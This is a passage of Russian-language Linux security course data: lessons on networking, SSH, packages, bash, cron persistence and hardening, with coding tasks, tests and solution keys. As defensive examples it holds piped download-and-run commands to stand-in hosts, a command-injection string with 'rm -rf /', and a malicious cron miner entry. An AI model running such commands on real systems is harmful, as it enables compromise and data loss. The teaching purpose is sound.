{id:'lx-net',t:'Linux: сеть',demo:['d-shell'],goal:'Проверите связь, найдёте открытые порты и поймёте, кто с кем говорит.',
s:'Если телефон молчит, вы проверяете по порядку: включён ли, есть ли сигнал, верный ли номер. С сетью так же: идём от своего компьютера к чужому, шаг за шагом.',
body:X`<h3>Где я</h3><ul><li><code>ip a</code> — мои адреса.</li><li><code>ip r</code> — дороги. Строка <code>default via</code> — это роутер.</li><li><code>cat /etc/resolv.conf</code> — кто отвечает на вопросы DNS.</li></ul>
<h3>Лестница проверки</h3><ol><li><code>ping 127.0.0.1</code> — работает ли сеть внутри.</li><li><code>ping 10.0.0.1</code> — виден ли роутер.</li><li><code>ping 1.1.1.1</code> — есть ли интернет.</li><li><code>dig example.com</code> — работают ли имена.</li><li><code>curl -I https://example.com</code> — отвечает ли сайт.</li></ol><p>На какой ступеньке сломалось, там и причина.</p>
<h3>Открытые порты</h3><p><code>ss -tlnp</code> — кто слушает. Буквы: <b>t</b> — TCP, <b>l</b> — слушающие, <b>n</b> — числа, а не имена, <b>p</b> — программа.</p><ul><li><code>0.0.0.0:22</code> — открыто для всех адресов.</li><li><code>127.0.0.1:3306</code> — только для самого компьютера. Так и должна жить база.</li></ul><p><code>ss -tnp</code> без <code>l</code> покажет живые соединения: с кем мы говорим прямо сейчас.</p>
<h3>Подслушать самого себя</h3><p><code>sudo tcpdump -i eth0 port 53</code> — пакеты на своём сетевом интерфейсе. Слушать можно только свою сеть.</p>
<h3>Межсетевой экран</h3><p>Простой способ — <code>ufw</code>: <code>ufw default deny incoming</code>, <code>ufw allow 22</code>, <code>ufw enable</code>. Под капотом работает nftables. Сначала разрешите SSH, потом включайте, иначе останетесь снаружи.</p>`,
dig:X`<p>В списке <code>ss -tlnp</code> есть строка <code>0.0.0.0:4444 miner</code>.</p><ol><li>Порт 4444 не нужен ни одной нашей службе.</li><li>0.0.0.0: доступен всем.</li><li>Программа miner — чужая.</li><li>Закрыть порт экраном мало: программа останется. Находим процесс, сохраняем улики, останавливаем, ищем, откуда запускается.</li></ol>`,
err:['Решить, что сервер мёртв, если не отвечает ping: его часто запрещают.','Включить экран раньше, чем разрешить SSH.','Открыть базу на 0.0.0.0 «на пять минут».'],
sum:['Проверяем по лестнице: я, роутер, интернет, имена, сайт.','ss -tlnp — кто слушает.','0.0.0.0 — для всех, 127.0.0.1 — только для себя.'],
ex:{q:'Сверяем вывод ss с планом: что лишнее и что открыто слишком широко.',code:X`SS = """LISTEN 0.0.0.0:22 sshd
LISTEN 0.0.0.0:443 nginx
LISTEN 127.0.0.1:3306 mysqld
LISTEN 0.0.0.0:6379 redis
LISTEN 0.0.0.0:4444 miner"""

PLAN = {22: "всем", 443: "всем", 3306: "себе", 6379: "себе"}

for line in SS.splitlines():
    _, addr, prog = line.split()
    ip, port = addr.rsplit(":", 1)
    wide = ip in ("0.0.0.0", "[::]", "*")
    want = PLAN.get(int(port))
    if want is None:
        print(f"ЛИШНИЙ порт {port}: {prog}")
    elif want == "себе" and wide:
        print(f"ШИРОКО: {prog} на {port} виден всем, а должен только себе")
    else:
        print(f"ок: {prog} {addr}")`},
task:{q:'Напишите <code>public(text)</code>: по строкам вида <code>LISTEN 0.0.0.0:22 sshd</code> верните отсортированный список номеров портов, открытых для всех. Для всех — это адреса <code>0.0.0.0</code>, <code>*</code> и <code>[::]</code>. Повторы уберите.',
start:X`def public(text):
    return []

print(public("LISTEN 0.0.0.0:22 sshd\nLISTEN [::]:22 sshd\nLISTEN 127.0.0.1:3306 mysqld"))`,
check:X`assert public("LISTEN 0.0.0.0:22 sshd\nLISTEN [::]:22 sshd\nLISTEN 127.0.0.1:3306 mysqld") == [22], "Порт 22 нужен один раз, 3306 виден только себе"
assert public("LISTEN *:443 a\nLISTEN 0.0.0.0:80 b") == [80, 443], "Верните числа по возрастанию"
assert public("LISTEN [::1]:631 cups") == [], "[::1] — это тоже «только для себя»"
assert public("") == [], "Пустой ввод"`,
sol:X`def public(text):
    ports = set()
    for line in text.splitlines():
        ip, port = line.split()[1].rsplit(":", 1)
        if ip in ("0.0.0.0", "*", "[::]"):
            ports.add(int(port))
    return sorted(ports)

print(public("LISTEN 0.0.0.0:22 sshd\nLISTEN [::]:22 sshd\nLISTEN 127.0.0.1:3306 mysqld"))`},
quiz:[['Адрес 127.0.0.1:3306 означает, что база',['открыта всем, у кого есть пароль от базы','доступна только самому компьютеру','выключена'],1,'Именно так и надо.'],['ping роутера проходит, а dig нет. Что сломано?',['Кабель','DNS','Монитор'],1,'Связь есть, имена не работают.'],['Что сделать перед ufw enable?',['Перезагрузить','Разрешить SSH','Удалить nginx'],1,'Иначе потеряете доступ.']],
hw:'Выполните ss -tln на своём Linux или netstat -an в Windows. Объясните каждый слушающий порт.',
ref:[['ip -br a','Адреса коротко'],['ip neigh','Соседи в локальной сети'],['ss -tlnp','Кто слушает TCP'],['ss -ulnp','Кто слушает UDP'],['ss -tnp state established','Живые соединения'],['dig +short example.com','Только адрес'],['traceroute, mtr','По каким узлам идёт путь'],['curl -v https://сайт','Разговор с сайтом целиком'],['wget URL','Скачать файл'],['nc -zv 10.0.0.2 443','Открыт ли порт на своём сервере'],['sudo tcpdump -i any -w файл.pcap','Записать пакеты для Wireshark'],['sudo ufw status numbered','Правила экрана с номерами'],['sudo ufw allow from 10.0.0.0/24 to any port 22','SSH только из офиса'],['sudo nft list ruleset','Все правила nftables'],['/etc/hosts','Свои имена для адресов']]},

{id:'lx-ssh',t:'Linux: SSH и ключи',demo:['d-shell'],goal:'Настроите безопасный вход на сервер по ключу.',
s:'Пароль можно подсмотреть и подобрать. Ключ SSH — это замок и ключ, сделанные друг для друга. Замок вешаем на сервер, ключ никому не показываем. По сети он не передаётся никогда.',
body:X`<h3>Как это работает</h3><p><code>ssh anna@10.0.0.2</code> открывает командную строку другого компьютера внутри шифрованного канала. Пара ключей: <b>открытый</b> (<code>.pub</code>) лежит на сервере, <b>закрытый</b> остаётся у вас. Сервер присылает задачку, решить её может только закрытый ключ.</p>
<h3>Три шага</h3><ol><li><code>ssh-keygen -t ed25519</code> — создать пару. Поставьте фразу-пароль: украденный файл без неё бесполезен.</li><li><code>ssh-copy-id anna@10.0.0.2</code> — положить открытый ключ на сервер, в <code>~/.ssh/authorized_keys</code>.</li><li><code>ssh anna@10.0.0.2</code> — войти.</li></ol>
<h3>Отпечаток сервера</h3><p>При первом входе SSH показывает отпечаток. Сверьте его с настоящим. Если однажды появится «REMOTE HOST IDENTIFICATION HAS CHANGED», сервер переустановили или между вами кто-то стоит. Не отвечайте «да», пока не выяснили.</p>
<h3>Права на файлы</h3><p>Папка <code>.ssh</code> — 700, закрытый ключ — 600. Если ключ читают другие, SSH откажется им пользоваться.</p>
<h3>Настройка сервера</h3><p>В <code>/etc/ssh/sshd_config</code>:</p><ul><li><code>PermitRootLogin no</code> — root снаружи не входит;</li><li><code>PasswordAuthentication no</code> — подбирать нечего;</li><li><code>AllowUsers anna oleg</code> — только эти люди;</li><li><code>MaxAuthTries 3</code>.</li></ul><p>Проверьте файл: <code>sudo sshd -t</code>. Перезапустите службу и <b>не закрывайте старое окно</b>, пока не войдёте в новом.</p>
<h3>Запасной вход злодея</h3><p>Дописал свой открытый ключ в чужой <code>authorized_keys</code> — и смена пароля его не остановит. Проверяйте эти файлы.</p>`,
dig:X`<p>В <code>authorized_keys</code> Олега две строки: <code>oleg@lab</code> и <code>x@evil</code>.</p><ol><li>Одна строка — один ключ, который пускают.</li><li>Подпись в конце может быть любой, это просто заметка. Но вторую Олег не узнаёт.</li><li>Значит, кто-то вошёл под Олегом и оставил себе ключ.</li><li>Убираем строку, меняем пароль, закрываем открытые входы и смотрим журнал: когда и откуда входили по этому ключу.</li></ol>`,
err:['Отправить кому-то закрытый ключ вместо файла .pub.','Держать один и тот же ключ без фразы на пяти компьютерах.','Перезапустить sshd с ошибкой в настройках и закрыть единственное окно.'],
sum:['.pub раздаём, закрытый ключ храним.','Вход по паролю и вход root снаружи отключаем.','authorized_keys — любимый запасной вход взломщика.'],
ex:{q:'Проверяем настройки sshd: что исправить и почему.',code:X`CONFIG = """Port 22
PermitRootLogin yes
PasswordAuthentication yes
# MaxAuthTries 6
X11Forwarding no"""

GOOD = {
    "PermitRootLogin": ("no", "root не должен входить снаружи"),
    "PasswordAuthentication": ("no", "пароль можно подобрать, ключ нет"),
    "MaxAuthTries": ("3", "меньше попыток на одно соединение"),
    "X11Forwarding": ("no", "лишняя возможность"),
}
now = {}
for line in CONFIG.splitlines():
    line = line.strip()
    if line and not line.startswith("#"):
        key, value = line.split(maxsplit=1)
        now.setdefault(key, value)      # sshd берёт первое значение

for key, (want, why) in GOOD.items():
    have = now.get(key, "не задано")
    print("ок     " if have == want else "ИСПРАВЬ", key, have, "->", want, "" if have == want else f"({why})")`},
task:{q:'Напишите <code>strangers(authorized, known)</code>. <code>authorized</code> — текст файла <code>authorized_keys</code>, <code>known</code> — множество разрешённых ключей (вторая часть строки). Верните список <b>подписей</b> незнакомых ключей. Подпись — всё после ключа; если её нет, верните <code>"без подписи"</code>. Пустые строки и строки с <code>#</code> пропускайте.',
start:X`def strangers(authorized, known):
    return []

print(strangers("ssh-ed25519 AAA oleg@lab\nssh-ed25519 BBB x@evil", {"AAA"}))`,
check:X`assert strangers("ssh-ed25519 AAA oleg@lab\nssh-ed25519 BBB x@evil", {"AAA"}) == ["x@evil"], "Ключ BBB не из списка"
assert strangers("# мои ключи\n\nssh-rsa CCC", set()) == ["без подписи"], "Комментарии и пустые строки пропустите, подписи может не быть"
assert strangers("ssh-ed25519 BBB oleg@lab", {"AAA"}) == ["oleg@lab"], "Подписи верить нельзя: сравнивайте сам ключ"`,
sol:X`def strangers(authorized, known):
    out = []
    for line in authorized.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split(maxsplit=2)
        if parts[1] not in known:
            out.append(parts[2] if len(parts) > 2 else "без подписи")
    return out

print(strangers("ssh-ed25519 AAA oleg@lab\nssh-ed25519 BBB x@evil", {"AAA"}))`},
quiz:[['Какой файл можно отправить администратору?',['id_ed25519','id_ed25519.pub','Оба'],1,'Только открытый ключ.'],['Сервер вдруг сменил отпечаток. Что делать?',['Ответить yes: сервер, наверное, просто обновили','Сначала узнать у администратора почему','Выключить компьютер'],1,'Возможно, между вами посредник.'],['Чем вход по ключу лучше пароля?',['Короче','Нечего подбирать и подсматривать','Он работает, даже когда сервер выключен'],1,'Закрытый ключ не покидает ваш компьютер.']],
hw:'Создайте пару ключей ed25519 с фразой и добавьте открытый ключ в свой аккаунт GitHub.',
ref:[['ssh-keygen -t ed25519 -C "anna laptop"','Создать ключ с подписью'],['ssh-copy-id anna@сервер','Положить открытый ключ на сервер'],['ssh -i ключ anna@сервер','Войти с нужным ключом'],['ssh -p 2222 anna@сервер','Другой порт'],['ssh-keygen -lf /etc/ssh/ssh_host_ed25519_key.pub','Отпечаток сервера'],['ssh-add, ssh-agent','Ввести фразу один раз за сеанс'],['scp файл anna@сервер:/tmp/','Скопировать файл'],['rsync -av папка/ anna@сервер:копия/','Копировать только изменения'],['ssh -J шлюз сервер','Войти через промежуточный сервер'],['ssh -L 8080:localhost:80 сервер','Открыть удалённый порт у себя'],['~/.ssh/config','Короткие имена для серверов'],['sudo sshd -t','Проверить настройки перед перезапуском'],['sudo sshd -T','Все действующие настройки'],['fail2ban','Блокирует адреса, которые подбирают пароли']]},

{id:'lx-pkg',t:'Linux: программы и обновления',demo:['d-shell'],goal:'Будете ставить программы безопасно и вовремя закрывать дыры.',
s:'Еду берут в магазине, где проверяют продукты, а не у незнакомца в подворотне. У Linux есть свой магазин — хранилище пакетов. На каждом пакете стоит пломба: подпись.',
body:X`<h3>Менеджер пакетов</h3><p>Программы ставят одной командой из проверенного хранилища. В Debian и Ubuntu это <code>apt</code>, в Fedora и RHEL — <code>dnf</code>, в Alpine — <code>apk</code>.</p><ul><li><code>sudo apt update</code> — обновить <b>список</b>. Сами программы не меняются.</li><li><code>sudo apt upgrade</code> — установить новые версии.</li><li><code>sudo apt install имя</code>, <code>sudo apt remove имя</code>.</li></ul>
<h3>Почему это безопасно</h3><p>Список пакетов подписан ключом разработчиков, а в списке записан отпечаток каждого файла. Подменили файл по дороге — отпечаток не сойдётся, и установка остановится.</p>
<h3>Где подстерегает беда</h3><ul><li><code>curl … | sudo bash</code> — чужой скрипт сразу получает права root. Сначала скачайте и прочитайте.</li><li>Случайное стороннее хранилище: его хозяин сможет обновить вам любую программу.</li><li>Похожие имена: <code>requets</code> вместо <code>requests</code>.</li><li>Ключ <code>--allow-unauthenticated</code> отключает проверку пломбы.</li></ul>
<h3>Обновления сами</h3><p>Пакет <code>unattended-upgrades</code> ставит исправления безопасности ночью. После обновления ядра нужна перезагрузка: старое работает, пока его не перезапустят. Файл <code>/var/run/reboot-required</code> напомнит.</p>
<h3>Проверить скачанное вручную</h3><p>На сайте рядом с файлом лежит отпечаток. Посчитайте свой: <code>sha256sum файл</code>. Совпал — файл скачался целым. От подмены на самом сайте защищает только подпись: <code>gpg --verify</code>.</p>`,
dig:X`<p>Команда <code>curl http://site.test/i.sh | sudo bash</code>. Что не так?</p><ol><li><code>http</code> без s: по дороге скрипт могут подменить.</li><li>Сразу в <code>bash</code>: вы не видели, что внутри.</li><li><code>sudo</code>: выполнится с полными правами.</li><li>Как надо: скачать по https в файл, прочитать, сверить отпечаток или подпись, запустить без sudo, если root не нужен. А лучше найти пакет в хранилище.</li></ol>`,
err:['Сделать apt update и решить, что система обновлена.','Обновить nginx, но не перезапустить: в памяти старая версия с дырой.','Хранить программы, которыми никто не пользуется.'],
sum:['update — список, upgrade — программы.','Ставим из подписанного хранилища.','Меньше программ — меньше дыр.'],
ex:{q:'Сверяем установленные версии со списком исправлений.',code:X`installed = {"nginx": "1.18.0", "openssl": "3.0.15", "sudo": "1.9.5", "bash": "5.2.15"}
fixed_in = {"nginx": "1.24.0", "openssl": "3.0.15", "sudo": "1.9.12"}

def num(v):
    return [int(x) for x in v.split(".")]

for name, have in installed.items():
    need = fixed_in.get(name)
    if need and num(have) < num(need):
        print(f"ОБНОВИТЬ {name}: {have} -> {need}")
    else:
        print(f"ок       {name} {have}")

print()
print("Как текст :", "1.9.5" < "1.9.12", "- неверно, 5 сравнили с 1")
print("Как числа :", num("1.9.5") < num("1.9.12"), "- верно")`},
task:{q:'Напишите <code>verify(files, manifest)</code>. <code>files</code>: имя → содержимое (байты). <code>manifest</code> — текст в виде <code>sha256sum</code>: в каждой строке отпечаток, два пробела, имя. Верните словарь: имя → <code>"ok"</code>, <code>"изменён"</code> или <code>"нет файла"</code> для каждого имени из списка.',
start:X`import hashlib

def verify(files, manifest):
    return {}

h = hashlib.sha256(b"hello").hexdigest()
print(verify({"a": b"hello"}, h + "  a\n" + h + "  b"))`,
check:X`import hashlib as _l
_h = _l.sha256(b"hello").hexdigest()
assert verify({"a": b"hello"}, _h + "  a\n" + _h + "  b") == {"a": "ok", "b": "нет файла"}, "a совпал, файла b нет"
assert verify({"a": b"virus"}, _h + "  a") == {"a": "изменён"}, "Отпечаток не совпал"
assert verify({"my file": b"hello"}, _h + "  my file") == {"my file": "ok"}, "В имени может быть пробел: делите только по первому разделителю"`,
sol:X`import hashlib

def verify(files, manifest):
    out = {}
    for line in manifest.splitlines():
        want, name = line.split(maxsplit=1)
        if name not in files:
            out[name] = "нет файла"
        else:
            good = hashlib.sha256(files[name]).hexdigest() == want
            out[name] = "ok" if good else "изменён"
    return out

h = hashlib.sha256(b"hello").hexdigest()
print(verify({"a": b"hello"}, h + "  a\n" + h + "  b"))`},
quiz:[['Что делает apt update?',['Ставит новые программы','Обновляет список доступных версий','Чистит диск'],1,'Программы обновит upgrade.'],['Чем опасно curl … | sudo bash?',['Скачивание и установка вместе идут очень медленно и рвутся','Чужой код выполняется с правами root, не показав себя','Занимает место'],1,'Сначала читаем, потом запускаем.'],['Совпал отпечаток с того же сайта. От чего это защищает?',['От всего','От повреждения при скачивании','От вирусов: заражённый файл не совпал бы'],1,'Если взломали сам сайт, заменят и отпечаток. Нужна подпись.']],
hw:'Обновите свою систему прямо сейчас. Посмотрите, сколько пакетов ждало исправления.',
ref:[['apt list --upgradable','Что можно обновить'],['sudo apt install ./файл.deb','Поставить скачанный пакет'],['sudo apt autoremove','Убрать ненужное'],['apt show имя','Описание пакета'],['dpkg -l','Все установленные пакеты'],['dpkg -S /usr/bin/ssh','Какому пакету принадлежит файл'],['dpkg -V','Какие файлы пакетов изменены'],['apt-mark hold имя','Не обновлять этот пакет'],['/etc/apt/sources.list.d/','Подключённые хранилища'],['sha256sum -c SHA256SUMS','Сверить все файлы по списку'],['gpg --verify файл.sig файл','Проверить подпись'],['sudo needrestart','Что перезапустить после обновления'],['dnf upgrade --security','Fedora и RHEL: только исправления безопасности'],['snap, flatpak','Программы в отдельной песочнице']]},

{id:'lx-bash',t:'Linux: скрипты bash',demo:['d-shell'],goal:'Напишете скрипты, которые делают скучную работу за вас и не ломаются.',
s:'Если вы третий день вводите одни и те же пять команд, запишите их в файл. Получится скрипт: список дел, который компьютер выполнит сам, в любой час и без ошибок.',
body:X`<h3>Первый скрипт</h3><pre>#!/bin/bash
echo "Привет, $USER"
df -h /</pre><p>Первая строка говорит, чем запускать. Дальше: <code>chmod +x hello.sh</code> и <code>./hello.sh</code>.</p>
<h3>Переменные</h3><p><code>NAME=anna</code> — <b>без пробелов</b> вокруг знака равно. Взять значение: <code>"$NAME"</code>. Результат команды: <code>TODAY=$(date)</code>. Слова после имени скрипта: <code>$1</code>, <code>$2</code>, все сразу — <code>"$@"</code>.</p>
<h3>Кавычки решают всё</h3><ul><li>Двойные <code>"$X"</code>: значение подставится, но останется одним куском.</li><li>Одинарные <code>'$X'</code>: ничего не подставится.</li><li>Без кавычек: значение разрежется по пробелам, а звёздочки раскроются. <b>Главный источник ошибок.</b></li></ul>
<h3>Условия и циклы</h3><pre>if [ -f "$1" ]; then
  echo "файл есть"
else
  echo "нет файла"
fi

for f in *.log; do
  gzip "$f"
done</pre><p>Пробелы внутри <code>[ … ]</code> обязательны. Проверки: <code>-f</code> файл, <code>-d</code> папка, <code>-z</code> пустая строка, <code>-eq</code>, <code>-gt</code> для чисел.</p>
<h3>Код выхода</h3><p>Каждая команда возвращает число: 0 — удача, остальное — ошибка. Оно лежит в <code>$?</code>.</p>
<h3>Безопасный скрипт</h3><ul><li>Вторая строка <code>set -euo pipefail</code>: остановиться при ошибке и при пустой переменной.</li><li>Все переменные в двойных кавычках.</li><li>Чужой текст не отдавать в <code>eval</code>.</li><li>Пароли не писать внутрь: их увидит любой, кто прочитает файл.</li><li>Проверять программой <code>shellcheck</code>.</li></ul>`,
dig:X`<p>Строка <code>rm -rf $DIR/*</code>. Что случится, если переменная DIR пустая?</p><ol><li>Подставляем пустоту: <code>rm -rf /*</code>.</li><li>Это удаление всей системы. Такое случалось в настоящих программах.</li><li>Исправляем: <code>set -u</code> остановит скрипт на пустой переменной.</li><li>И ещё лучше: <code>rm -rf "${"$"}{DIR:?}"/*</code>. Если DIR пустая, bash откажется выполнять строку.</li></ol>`,
err:['Написать X = 5 с пробелами: bash решит, что X — это команда.','Не взять переменную в кавычки: файл «мой отчёт.txt» превратится в два.','Запустить чужой скрипт, не прочитав.'],
sum:['Скрипт — это записанные по порядку команды.','Переменные всегда в двойных кавычках.','set -euo pipefail спасает от больших бед.'],
ex:{q:'Почему кавычки важны: показываем, как bash режет строку на слова.',code:X`import shlex

name = "мой отчёт.txt"
print("Без кавычек:", shlex.split(f"rm {name}"))
print("В кавычках :", shlex.split(f'rm "{name}"'))

evil = "a.txt; rm -rf /"
print()
print("Опасно     :", f"cat {evil}")
print("Безопасно  :", f"cat {shlex.quote(evil)}")
print("Одно слово?:", len(shlex.split("cat " + shlex.quote(evil))) == 2)`},
task:{q:'Напишите <code>lint(script)</code>: простую проверку скрипта. Верните список номеров строк (с 1), где есть <code>rm -rf</code> или <code>rm -r</code> и при этом есть переменная <code>$имя</code>, <b>не</b> взятая в двойные кавычки. Считаем, что переменная в кавычках, если перед <code>$</code> стоит <code>"</code>.',
start:X`import re

def lint(script):
    return []

print(lint('DIR=/tmp/x\nrm -rf $DIR\nrm -rf "$DIR"\necho $DIR'))`,
check:X`assert lint('DIR=/tmp/x\nrm -rf $DIR\nrm -rf "$DIR"\necho $DIR') == [2], "Опасна только вторая строка"
assert lint('rm -r $A "$B"') == [1], "Хватает одной переменной без кавычек"
assert lint('rm -rf /tmp/old') == [], "Переменных нет"
assert lint('$X\n\nrm -rf /srv/$X') == [3], "Переменная может стоять в середине пути"`,
sol:X`import re

def lint(script):
    out = []
    for i, line in enumerate(script.splitlines(), 1):
        if re.search(r"\brm -rf?\b", line) and re.search(r'(?<!")\$\w+', line):
            out.append(i)
    return out

print(lint('DIR=/tmp/x\nrm -rf $DIR\nrm -rf "$DIR"\necho $DIR'))`},
quiz:[['Как правильно задать переменную?',['X = 5','X=5','$X=5'],1,'Пробелы вокруг знака равно недопустимы.'],['Что даёт set -u?',['Ускоряет','Останавливает на пустой переменной','Скрывает ошибки, чтобы скрипт не прервался'],1,'Спасает от rm -rf /*.'],['Код выхода 0 означает',['ошибку','удачу','что команды нет'],1,'Любое другое число — ошибка.']],
hw:'Напишите скрипт, который раз в день копирует важную папку в архив с датой в имени. Проверьте его в shellcheck.',
ref:[['#!/usr/bin/env bash','Первая строка скрипта'],['set -euo pipefail','Останавливаться при любой ошибке'],['"$1", "$#", "$@"','Первое слово, сколько слов, все слова'],['read -r NAME','Спросить у человека'],['read -rs PASS','Спросить, не показывая на экране'],['while read -r line; do …; done < файл','Читать файл по строкам'],['[[ "$X" =~ ^[0-9]+$ ]]','Проверить, что это число'],['case "$1" in start) … ;; esac','Выбор из вариантов'],['f() { echo "$1"; }','Функция'],['mktemp','Безопасный временный файл'],["trap 'rm -f \"$TMP\"' EXIT",'Убрать за собой при выходе'],['bash -n скрипт','Проверить запись, не выполняя'],['bash -x скрипт','Показывать каждую команду'],['tar -czf backup-$(date +%F).tgz папка','Архив с датой'],['!','import shlex'],['shlex.quote("a; rm -rf /")','Безопасно взять в кавычки из Python',1]]},

{id:'lx-cron',t:'Linux: расписание и автозапуск',demo:['d-shell'],goal:'Научитесь ставить задания по часам и находить чужие.',
s:'Будильник будит вас каждое утро. У Linux есть свой будильник — cron. Полезный для вас и очень удобный для взломщика: вирус удалили, а через минуту будильник запускает его снова.',
body:X`<h3>Пять звёздочек</h3><pre>минута час день месяц день_недели команда
0 3 * * *   каждый день в 3:00
*/5 * * * * каждые 5 минут
30 6 * * 1  по понедельникам в 6:30
0 0 1 * *   первого числа в полночь</pre><p><code>*</code> — любой, <code>*/5</code> — каждый пятый, <code>1-5</code> — от и до, <code>1,15</code> — список. Воскресенье — 0 или 7.</p>
<h3>Где лежат задания</h3><ul><li><code>crontab -l</code> — мои, <code>crontab -e</code> — изменить.</li><li><code>/etc/crontab</code> и <code>/etc/cron.d/</code> — системные, там указан ещё и пользователь.</li><li><code>/etc/cron.daily/</code> — скрипты раз в день.</li><li><code>/var/spool/cron/</code> — задания всех людей, читает root.</li></ul>
<h3>Таймеры systemd</h3><p>Современная замена: <code>systemctl list-timers</code>. Есть журнал и видно, когда следующий запуск.</p>
<h3>Закрепление</h3><p>Так называют способы пережить перезагрузку и уборку. Где искать:</p><ol><li>cron и таймеры;</li><li>новые службы в <code>/etc/systemd/system</code>;</li><li>ключи в <code>authorized_keys</code>;</li><li>дописанные строки в <code>.bashrc</code> и <code>.profile</code>;</li><li>новые пользователи и второй UID 0;</li><li>подменённые программы и файл <code>/etc/ld.so.preload</code>.</li></ol><p>Проверяйте всё по списку: опытный злодей оставляет сразу несколько входов.</p>
<h3>Частые неприятности</h3><p>У cron почти пустой PATH: пишите полные пути. Вывод теряется: сохраняйте в журнал через <code>&gt;&gt; файл 2&gt;&amp;1</code>.</p>`,
dig:X`<p>Файл <code>/etc/cron.d/sysupdate</code>: <code>* * * * * www-data /tmp/.x/miner</code>.</p><ol><li>Имя sysupdate похоже на системное. Это маскировка.</li><li>Пять звёздочек: каждую минуту.</li><li>От имени www-data, то есть через сайт.</li><li>Программа в скрытой папке /tmp.</li><li>Порядок уборки: сохранить копию, удалить задание, <b>потом</b> остановить процесс. Иначе он вернётся через минуту.</li></ol>`,
err:['Удалить вирус раньше, чем его задание в cron.','Поставить задание на root, хотя хватило бы обычного пользователя.','Использовать короткие имена команд и удивляться, что cron их не находит.'],
sum:['Минута, час, день, месяц, день недели.','Проверяем cron, таймеры, службы, ключи, .bashrc.','Сначала убираем причину запуска, потом процесс.'],
ex:{q:'Программа читает расписание и говорит, когда сработает задание.',code:X`from datetime import datetime, timedelta

def part(rule, low, high):
    out = set()
    for p in rule.split(","):
        rng, _, step = p.partition("/")
        if rng == "*": a, b = low, high
        elif "-" in rng: a, b = map(int, rng.split("-"))
        else: a = b = int(rng)
        out |= set(range(a, b + 1, int(step or 1)))
    return out

def next_run(rule, now):
    m, h, d, mon, wd = rule.split()
    m, h, d, mon, wd = part(m, 0, 59), part(h, 0, 23), part(d, 1, 31), part(mon, 1, 12), part(wd, 0, 7)
    t = now.replace(second=0) + timedelta(minutes=1)
    while not (t.minute in m and t.hour in h and t.day in d and t.month in mon and t.isoweekday() % 7 in {x % 7 for x in wd}):
        t += timedelta(minutes=1)
    return t

now = datetime(2026, 12, 20, 12, 0)
for rule in ["0 3 * * *", "*/5 * * * *", "30 6 * * 1", "* * * * *"]:
    print(rule.ljust(13), "->", next_run(rule, now))`},
task:{q:'Напишите <code>suspicious(crontab)</code> для системного файла: в строке пять полей времени, пользователь и команда. Верните список <b>команд</b>, которые запускаются из <code>/tmp</code> или <code>/dev/shm</code>, либо содержат <code>curl</code> или <code>wget</code> вместе со знаком <code>|</code>. Пустые строки и комментарии пропускайте.',
start:X`def suspicious(crontab):
    return []

print(suspicious("0 3 * * * root /usr/bin/backup\n* * * * * www-data /tmp/.x/miner"))`,
check:X`assert suspicious("0 3 * * * root /usr/bin/backup\n* * * * * www-data /tmp/.x/miner") == ["/tmp/.x/miner"], "Подозрителен запуск из /tmp"
assert suspicious("# /tmp/a\n\n*/5 * * * * root curl http://e.test/a | bash") == ["curl http://e.test/a | bash"], "Верните команду целиком, с пробелами. Комментарии пропустите"
assert suspicious("0 1 * * * root curl https://ok.example/ping") == [], "curl без | здесь допустим"
assert suspicious("0 1 * * * root rm -r /tmp/old") == [], "Важно, что программа запускается ИЗ /tmp, а не упоминает её"`,
sol:X`def suspicious(crontab):
    out = []
    for line in crontab.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        cmd = line.split(maxsplit=6)[6]
        loads = ("curl" in cmd or "wget" in cmd) and "|" in cmd
        if cmd.startswith(("/tmp/", "/dev/shm/")) or loads:
            out.append(cmd)
    return out

print(suspicious("0 3 * * * root /usr/bin/backup\n* * * * * www-data /tmp/.x/miner"))`},
quiz:[['Когда сработает 0 3 * * * ?',['Каждые 3 минуты','Каждый день в 3:00','Третьего числа'],1,'Сначала минута, потом час.'],['Вирус возвращается через минуту. Почему?',['Он живой','Его запускает cron или служба','Антивирус восстановил его из карантина'],1,'Ищем причину запуска.'],['Что такое закрепление?',['Замена пароля на более крепкий','Способ пережить перезагрузку','Вид шифра'],1,'Взломщик хочет остаться надолго.']],
hw:'Посмотрите все задания на своём компьютере: crontab -l и systemctl list-timers, а в Windows — «Планировщик заданий».',
ref:[['crontab -l -u anna','Задания другого человека, нужен root'],['crontab -e','Изменить свои'],['@reboot команда','При каждом включении'],['@daily, @hourly','Короткая запись'],['ls -la /etc/cron.*','Все системные папки расписания'],['grep CRON /var/log/syslog','Что cron запускал'],['systemctl list-timers --all','Таймеры systemd'],['systemctl cat имя','Из чего состоит служба'],['ls -lt /etc/systemd/system','Недавно добавленные службы'],['at 23:00','Выполнить один раз в 23:00'],['0 3 * * * /opt/b.sh >> /var/log/b.log 2>&1','Задание с журналом'],['crontab.guru','Сайт, который объясняет расписание'],['T1053, T1543, T1098','Приёмы ATT&CK: расписание, служба, ключи']]},

{id:'lx-hard',t:'Linux: укрепляем сервер',demo:['d-shell'],goal:'Пройдёте по списку и превратите новый сервер в трудную цель.',
s:'Новый дом стоит с открытыми окнами. Мы обходим его один раз и закрываем всё лишнее. Вор не любит возиться: он пойдёт туда, где легче.',
body:X`<h3>Первый час нового сервера</h3><ol><li><b>Обновить всё</b> и включить автоматические исправления.</li><li><b>Свой пользователь</b> с sudo, вход root закрыть.</li><li><b>SSH только по ключу.</b></li><li><b>Экран:</b> запретить входящее, открыть только нужное.</li><li><b>Убрать лишние службы.</b> Нет службы — нечего взламывать.</li><li><b>Журналы</b> отправлять на другую машину.</li><li><b>Копии</b> настроить и один раз восстановить.</li><li><b>Время</b> синхронизировать: без этого журналы не сопоставить.</li></ol>
<h3>Следующий слой</h3><ul><li><b>fail2ban</b> — блокирует подбирающих пароли.</li><li><b>AppArmor</b> или <b>SELinux</b> — у каждой программы список разрешённого. Взломанный сайт не прочитает чужое.</li><li><b>auditd</b> — подробный журнал: кто трогал важный файл.</li><li><b>AIDE</b> — отпечатки системных файлов, замечает подмену.</li><li>Настройки службы в systemd: <code>NoNewPrivileges=yes</code>, <code>ProtectSystem=strict</code>, <code>PrivateTmp=yes</code>.</li></ul>
<h3>Проверить себя</h3><p><code>sudo lynis audit system</code> пройдёт сотни пунктов и даст советы. Готовые списки требований — <b>CIS Benchmarks</b>.</p>
<h3>Настройка кодом</h3><p>Один сервер можно настроить руками, десять — уже нет. Ansible применяет один и тот же описанный набор ко всем, и через год видно, что и зачем меняли.</p>`,
